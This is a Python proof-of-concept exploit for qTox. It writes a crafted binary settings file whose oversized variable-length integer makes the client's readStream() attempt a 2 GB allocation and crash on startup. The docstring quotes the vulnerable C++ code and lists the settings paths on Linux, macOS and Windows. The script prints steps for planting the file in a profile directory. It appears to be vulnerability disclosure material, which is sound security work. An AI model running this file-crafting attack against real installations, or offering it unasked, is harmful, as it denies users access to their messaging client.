#!/usr/bin/env python3
"""
PoC: qTox SettingsSerializer readStream() OOM Crash
CVE-1: Unbounded allocation in VInt decoder

Attack vector: Craft a malicious <profile>.ini file that,
when loaded by qTox on startup, triggers a huge allocation
via QByteArray::resize() (OOM/crash).

The settings file format (serialized mode) is:
  [4 bytes] Magic: 0x51 0x54 0x4F 0x58 ("QTOX")
  [N bytes] Serialized settings records

Each record starts with a RecordTag byte, followed by VInt-encoded
key/value pairs.

The VInt format encodes an integer in variable-length bytes:
  - Each byte's lower 7 bits contribute to the value
  - Bit 7 (0x80) indicates continuation
  - Shift amounts: 0, 7, 14, 21, 28, ...

The bug: readStream() has NO guard on the shift count or the
accumulated value before calling data.resize(num), unlike
dataToVInt() which checks num2 > intWidth.

Vulnerable code (src/persistence/settingsserializer.cpp:73-83):

    QDataStream& readStream(QDataStream& dataStream, QByteArray& data)
    {
        char num3;
        int num = 0;
        int num2 = 0;
        do {
            dataStream.readRawData(&num3, 1);
            num |= (num3 & 0x7f) << num2;    // Signed left-shift UB
            num2 += 7;
        } while ((num3 & 0x80) != 0);        // NO bounds check on num2 or num
        data.resize(num);                     // Unbounded allocation
        dataStream.readRawData(data.data(), num);
        return dataStream;
    }

Settings file location:
  Linux:   ~/.config/tox/<profile>.ini
  macOS:   ~/Library/Application Support/Tox/<profile>.ini
  Windows: %APPDATA%\\tox\\<profile>.ini

When the .ini file starts with the "QTOX" magic bytes (0x51 0x54 0x4F 0x58),
SettingsSerializer reads it in serialized binary mode (readSerialized()),
which exercises the vulnerable readStream() path. Otherwise it is parsed
as a regular QSettings INI file, which is not vulnerable.
"""

import os
import sys


def encode_vint(value):
    """Encode an integer as a VInt byte sequence (matches qTox format)."""
    result = bytearray()
    while value >= 0x80:
        result.append((value & 0x7F) | 0x80)
        value >>= 7
    result.append(value & 0x7F)
    return bytes(result)


def craft_oom_crash_settings():
    """
    Craft a settings file that causes OOM crash.
    The VInt in readStream() decodes a size that triggers
    QByteArray::resize() with a huge value.
    """
    magic = b'\x51\x54\x4F\x58'  # "QTOX"

    # RecordTag::Value = 0x00 (first enum value)
    # The readStream for QByteArray reads a VInt size, then that many bytes.
    # Encode a VInt that decodes to 0x7FFFFFFF (INT_MAX = 2GB)
    # This will cause QByteArray::resize(0x7FFFFFFF) -> OOM crash
    tag = bytes([0x00])

    # VInt encoding of 0x7FFFFFFF (2147483647)
    huge_size = encode_vint(0x7FFFFFFF)

    # Key: VInt-encoded size + key data
    key_data = b"A"
    key_vint = encode_vint(len(key_data))

    # Value: VInt-encoded huge size (but we provide very few actual bytes)
    # This triggers: data.resize(0x7FFFFFFF) -> OOM allocation
    value_vint = huge_size

    payload = magic + tag + key_vint + key_data + value_vint
    return payload


def main():
    if len(sys.argv) < 2:
        print(f"Usage: {sys.argv[0]} <output_path>")
        print(f"  Creates a malicious qTox settings file that crashes the client on load.")
        sys.exit(1)

    output_path = sys.argv[1]
    payload = craft_oom_crash_settings()

    with open(output_path, 'wb') as f:
        f.write(payload)

    print(f"[+] Malicious settings file written to: {output_path}")
    print(f"[+] File size: {len(payload)} bytes")
    print()
    print(f"[*] Settings file locations by platform:")
    print(f"    Linux:   ~/.config/tox/<profile>.ini")
    print(f"    macOS:   ~/Library/Application Support/Tox/<profile>.ini")
    print(f"    Windows: %APPDATA%\\tox\\<profile>.ini")
    print()
    print(f"[!] To trigger the crash:")
    print(f"    1. Locate the profile's .ini settings file")
    print(f"       (e.g. ~/.config/tox/myprofile.ini on Linux)")
    print(f"    2. Replace it with the generated file")
    print(f"    3. Start qTox -> it will crash during settings deserialization")
    print()
    print(f"    Alternative (does not require overwriting existing settings):")
    print(f"    Create a new profile directory and place the file as <name>.ini")
    print()
    print(f"[!] The crash occurs in:")
    print(f"    src/persistence/settingsserializer.cpp:readStream()")
    print(f"    The VInt size decoder lacks bounds checking before QByteArray::resize()")


if __name__ == "__main__":
    main()